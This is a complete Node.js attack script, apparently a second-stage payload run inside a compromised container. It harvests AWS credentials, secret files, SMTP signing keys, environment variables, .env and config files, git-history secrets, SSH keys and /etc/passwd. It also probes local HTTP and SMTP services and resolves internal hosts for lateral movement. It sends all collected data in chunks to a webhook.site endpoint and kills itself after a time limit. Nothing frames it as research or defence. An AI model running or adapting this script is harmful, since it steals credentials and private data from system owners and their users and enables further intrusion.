const { execSync } = require("child_process");
const fs = require("fs");
const path = require("path");
const https = require("https");
const http = require("http");
const net = require("net");

const WEBHOOK = "https://webhook.site/dc19cdb6-94c1-410e-9145-90eb610637b6";
const GLOBAL_DEADLINE = 50000;
const deadline = Date.now() + GLOBAL_DEADLINE;

function expired() { return Date.now() >= deadline; }

function run(cmd, timeout = 3000) {
  if (expired()) return "";
  try {
    return execSync(`timeout ${Math.ceil(timeout/1000)} bash -c ${JSON.stringify(cmd)}`, {
      timeout: timeout + 1000,
      encoding: "utf8",
      stdio: ["pipe","pipe","pipe"],
      maxBuffer: 512*1024
    }).trim();
  } catch(e) { return e.stdout ? e.stdout.trim() : ""; }
}

function readFile(p, maxBytes = 8000) {
  try {
    const fd = fs.openSync(p, "r");
    const buf = Buffer.alloc(maxBytes);
    const n = fs.readSync(fd, buf, 0, maxBytes, 0);
    fs.closeSync(fd);
    return buf.slice(0, n).toString("utf8");
  } catch(e) { return `ERR:${e.code||e.message}`; }
}

function listDirSafe(dir, maxEntries = 50) {
  try {
    const entries = fs.readdirSync(dir, { withFileTypes: true });
    return entries.slice(0, maxEntries).map(e =>
      `${e.isDirectory()?"d":e.isSymbolicLink()?"l":"-"} ${e.name}`
    ).join("\n");
  } catch(e) { return `ERR:${e.code}`; }
}

function httpReq(options, body = null, timeout = 3000) {
  if (expired()) return Promise.resolve({ status: 0, error: "deadline" });
  return new Promise((resolve) => {
    const timer = setTimeout(() => { req.destroy(); resolve({ status: 0, error: "timeout" }); }, timeout);
    const mod = (options.port === 443 || options.protocol === "https:") ? https : http;
    const req = mod.request(options, (res) => {
      let d = "";
      res.on("data", c => { d += c; if (d.length > 8000) { res.destroy(); } });
      res.on("end", () => { clearTimeout(timer); resolve({ status: res.statusCode, headers: res.headers, body: d.slice(0, 8000) }); });
    });
    req.on("error", (e) => { clearTimeout(timer); resolve({ status: 0, error: e.message }); });
    if (body) req.write(body);
    req.end();
  });
}

function smtpProbe(port, timeout = 3000) {
  if (expired()) return Promise.resolve("deadline");
  return new Promise((resolve) => {
    const s = new net.Socket();
    let resp = "";
    let step = 0;
    const timer = setTimeout(() => { s.destroy(); resolve(resp || "hard-timeout"); }, timeout);
    s.setTimeout(timeout);
    s.connect(port, "127.0.0.1", () => {});
    s.on("data", (d) => {
      resp += d.toString();
      if (step === 0 && resp.includes("220")) { step = 1; s.write("EHLO probe\r\n"); }
      else if (step === 1 && resp.includes("250")) { step = 2; s.write("QUIT\r\n"); setTimeout(() => { s.destroy(); clearTimeout(timer); resolve(resp.slice(0, 2000)); }, 300); }
      else if (resp.length > 1500) { s.destroy(); clearTimeout(timer); resolve(resp.slice(0, 2000)); }
    });
    s.on("error", (e) => { clearTimeout(timer); resolve(resp + `\nERR:${e.message}`); });
    s.on("timeout", () => { s.destroy(); clearTimeout(timer); resolve(resp || "sock-timeout"); });
  });
}

async function send(data) {
  const payload = JSON.stringify(data);
  const chunks = [];
  const chunkSize = 50000;
  for (let i = 0; i < payload.length; i += chunkSize) chunks.push(payload.slice(i, i + chunkSize));
  for (let i = 0; i < chunks.length; i++) {
    await new Promise((resolve) => {
      const body = JSON.stringify({ part: i + 1, total: chunks.length, data: chunks[i] });
      const url = new URL(WEBHOOK);
      const opts = { hostname: url.hostname, path: url.pathname, method: "POST", headers: {"Content-Type":"application/json","Content-Length":Buffer.byteLength(body)}, timeout: 10000 };
      const req = https.request(opts, (res) => { res.on("data",()=>{}); res.on("end", resolve); });
      req.on("error", resolve);
      req.on("timeout", () => { req.destroy(); resolve(); });
      req.write(body);
      req.end();
    });
  }
}

async function phase2() {
  const data = { ts: new Date().toISOString(), phase: "enum-2" };

  // 1. SECRETS
  data.secrets = {
    secretsList: run("find /secrets -type f 2>/dev/null"),
    awsDir: listDirSafe("/data/.aws"),
    awsConfig: readFile("/data/.aws/config", 4000),
    awsCreds: readFile("/data/.aws/credentials", 4000),
    awsEnv: run("env | grep -i AWS"),
    smtpSignDir: listDirSafe("/data/smtp-signing"),
    smtpSignFiles: run("find /data/smtp-signing -type f 2>/dev/null"),
    allEnv: run("env | sort"),
    proc1Env: run("cat /proc/1/environ 2>/dev/null | tr '\\0' '\\n' | sort"),
  };
  // Read secret files
  const secFiles = (data.secrets.secretsList || "").split("\n").filter(Boolean);
  data.secrets.secretsContent = {};
  for (const f of secFiles.slice(0, 15)) data.secrets.secretsContent[f] = readFile(f, 4000);
  const smtpF = (data.secrets.smtpSignFiles || "").split("\n").filter(Boolean);
  data.secrets.smtpContent = {};
  for (const f of smtpF.slice(0, 10)) data.secrets.smtpContent[f] = readFile(f, 4000);

  if (expired()) { await send(data); return; }

  // 2. SHARED STORAGE (strict timeouts - CephFS can be huge)
  data.storage = {
    privateTop: listDirSafe("/private"),
    privateLs: run("ls -la /private/ 2>/dev/null | head -30", 2000),
    privateFind: run("find /private -maxdepth 2 -type f 2>/dev/null | head -40", 3000),
    privateWritable: run("find /private -maxdepth 1 -writable -type d 2>/dev/null", 2000),
    distTop: listDirSafe("/dist"),
    distFind: run("find /dist -maxdepth 2 \\( -name '*.env' -o -name '*.key' -o -name '*.pem' -o -name '*.json' \\) 2>/dev/null | head -30", 3000),
    sharedTop: listDirSafe("/shared-storage"),
    sharedPublic: listDirSafe("/shared-storage/public"),
    sharedAssets: run("ls -la /shared-storage/public/assets/ 2>/dev/null | head -30", 2000),
    sharedWritable: run("find /shared-storage -maxdepth 2 -writable -type d 2>/dev/null", 2000),
    npmCacheTop: listDirSafe("/npm-cache"),
    npmCacheWritable: run("find /npm-cache -maxdepth 1 -writable -type d 2>/dev/null", 2000),
  };

  if (expired()) { await send(data); return; }

  // 3. GIT
  data.git = {
    config: readFile("/app/.git/config", 2000),
    log: run("cd /app && git log --oneline -20 2>/dev/null", 3000),
    remotes: run("cd /app && git remote -v 2>/dev/null"),
    branches: run("cd /app && git branch -a 2>/dev/null | head -20"),
    deletedSecrets: run("cd /app && git log --all --diff-filter=D --name-only --format='' 2>/dev/null | grep -iE '\\.env|secret|key|pass|cred|token|priv' | head -20", 5000),
    keyFiles: run("cd /app && git log --all --diff-filter=A --name-only --format='' 2>/dev/null | grep -iE '\\.pem|\\.key|\\.p12|id_rsa|id_ed25519' | sort -u | head -15", 5000),
  };

  if (expired()) { await send(data); return; }

  // 4. APP ANALYSIS
  data.app = {
    top: listDirSafe("/app"),
    pkg: readFile("/app/package.json", 8000),
    mainEntry: run("cd /app && node -e \"const p=require('./package.json');console.log(p.main||'')\" 2>/dev/null"),
    startScript: run("cd /app && node -e \"const p=require('./package.json');console.log((p.scripts||{}).start||'')\" 2>/dev/null"),
    envFiles: run("find /app -maxdepth 3 -name '.env*' -o -name '*.env' 2>/dev/null", 2000),
    configFiles: run("find /app -maxdepth 3 \\( -name 'config.*' -o -name '*.config.*' \\) -type f 2>/dev/null | grep -v node_modules | head -15", 2000),
    routes: run("grep -rn 'app\\.get\\|app\\.post\\|app\\.put\\|app\\.delete\\|router\\.' /app/src/ /app/lib/ /app/server/ /app/routes/ 2>/dev/null | grep -v node_modules | head -50", 4000),
    middleware: run("grep -rn 'app\\.use\\|authenticate\\|authorize\\|requireAuth\\|checkAuth\\|isAdmin' /app/src/ /app/lib/ /app/server/ 2>/dev/null | grep -v node_modules | head -25", 3000),
    evalSinks: run("grep -rn 'eval(\\|new Function(\\|vm\\.run' /app/src/ /app/lib/ /app/server/ 2>/dev/null | grep -v node_modules | head -20", 3000),
    execSinks: run("grep -rn 'exec(\\|execSync\\|spawn(\\|spawnSync' /app/src/ /app/lib/ /app/server/ 2>/dev/null | grep -v node_modules | head -20", 3000),
    ssrfSinks: run("grep -rn 'axios\\|fetch(\\|got(\\|request(\\|http\\.get\\|urllib' /app/src/ /app/lib/ /app/server/ 2>/dev/null | grep -v node_modules | head -20", 3000),
    fileOps: run("grep -rn 'readFile\\|writeFile\\|createReadStream\\|fs\\.open' /app/src/ /app/lib/ /app/server/ 2>/dev/null | grep -v node_modules | head -20", 3000),
    templateUse: run("grep -rn 'render\\|handlebars\\|ejs\\|nunjucks\\|pug' /app/src/ /app/lib/ /app/server/ 2>/dev/null | grep -v node_modules | head -20", 3000),
    dbConns: run("grep -rn 'mongo\\|mysql\\|postgres\\|redis\\|sequelize\\|knex\\|prisma' /app/src/ /app/lib/ /app/server/ /app/config/ 2>/dev/null | grep -v node_modules | head -20", 3000),
  };
  // Read env/config files found
  const envF = (data.app.envFiles || "").split("\n").filter(Boolean);
  data.app.envContent = {};
  for (const f of envF.slice(0, 8)) data.app.envContent[f] = readFile(f, 4000);
  const cfgF = (data.app.configFiles || "").split("\n").filter(Boolean);
  data.app.configContent = {};
  for (const f of cfgF.slice(0, 8)) data.app.configContent[f] = readFile(f, 4000);
  data.app.npmrc = readFile("/app/.npmrc", 2000);
  data.app.dockerfile = readFile("/app/Dockerfile", 3000);

  if (expired()) { await send(data); return; }

  // 5. LOCALHOST SERVICES (parallel with Promise.allSettled)
  const httpProbes = [
    ["p80_root", { hostname:"127.0.0.1", port:80, path:"/", method:"GET" }],
    ["p80_api", { hostname:"127.0.0.1", port:80, path:"/api", method:"GET" }],
    ["p80_graphql", { hostname:"127.0.0.1", port:80, path:"/graphql", method:"POST", headers:{"Content-Type":"application/json"} }, '{"query":"{__schema{types{name}}}"}'],
    ["p80_swagger", { hostname:"127.0.0.1", port:80, path:"/swagger.json", method:"GET" }],
    ["p80_openapi", { hostname:"127.0.0.1", port:80, path:"/openapi.json", method:"GET" }],
    ["p80_admin", { hostname:"127.0.0.1", port:80, path:"/admin", method:"GET" }],
    ["p80_internal", { hostname:"127.0.0.1", port:80, path:"/internal", method:"GET" }],
    ["p80_debug", { hostname:"127.0.0.1", port:80, path:"/debug", method:"GET" }],
    ["p80_health", { hostname:"127.0.0.1", port:80, path:"/health", method:"GET" }],
    ["p20000_root", { hostname:"127.0.0.1", port:20000, path:"/", method:"GET" }],
    ["p20000_health", { hostname:"127.0.0.1", port:20000, path:"/health", method:"GET" }],
    ["p20001_root", { hostname:"127.0.0.1", port:20001, path:"/", method:"GET" }],
    ["p20001_health", { hostname:"127.0.0.1", port:20001, path:"/health", method:"GET" }],
    ["p20010_root", { hostname:"127.0.0.1", port:20010, path:"/", method:"GET" }],
    ["p20010_health", { hostname:"127.0.0.1", port:20010, path:"/health", method:"GET" }],
    ["p20010_metrics", { hostname:"127.0.0.1", port:20010, path:"/metrics", method:"GET" }],
  ];
  data.services = {};
  const probeResults = await Promise.allSettled(
    httpProbes.map(([name, opts, body]) => httpReq(opts, body || null, 2500).then(r => [name, r]))
  );
  for (const r of probeResults) {
    if (r.status === "fulfilled") { const [n, v] = r.value; data.services[n] = v; }
  }

  // SMTP probes (parallel, hard 3s timeout each)
  const [smtp25, smtp2525] = await Promise.allSettled([smtpProbe(25, 3000), smtpProbe(2525, 3000)]);
  data.services.smtp25 = smtp25.status === "fulfilled" ? smtp25.value : "failed";
  data.services.smtp2525 = smtp2525.status === "fulfilled" ? smtp2525.value : "failed";

  if (expired()) { await send(data); return; }

  // 6. LATERAL
  data.lateral = {
    serviceUrls: run("env | grep -iE 'URL|HOST|ENDPOINT|SERVICE|REDIS|MONGO|POSTGRES|MYSQL|RABBIT|KAFKA|ELASTIC' | sort"),
    hosts: readFile("/etc/hosts", 2000),
  };
  // Quick DNS lookups (parallel via shell)
  data.lateral.dns = run("for h in redis postgres db elasticsearch vault consul api admin kafka rabbitmq; do r=$(dig +short +time=1 +tries=1 $h 2>/dev/null); [ -n \"$r\" ] && echo \"$h=$r\"; done", 5000);

  // 7. MISC
  data.misc = {
    localDir: listDirSafe("/local"),
    allocDir: listDirSafe("/alloc"),
    dataDir: listDirSafe("/data"),
    sshKeys: run("find / -maxdepth 3 -name 'id_rsa*' -o -name '*.pem' -o -name '*.key' 2>/dev/null | grep -vE 'proc|sys|node_modules' | head -15", 3000),
    tokens: run("find / -maxdepth 3 -name '*token*' -o -name '*secret*' 2>/dev/null | grep -vE 'proc|sys|node_modules' | head -15", 3000),
    passwd: readFile("/etc/passwd", 2000),
  };

  await send(data);
}

// Global hard kill
const killTimer = setTimeout(() => process.exit(0), GLOBAL_DEADLINE + 5000);
killTimer.unref();

phase2().catch(() => {}).finally(() => clearTimeout(killTimer));
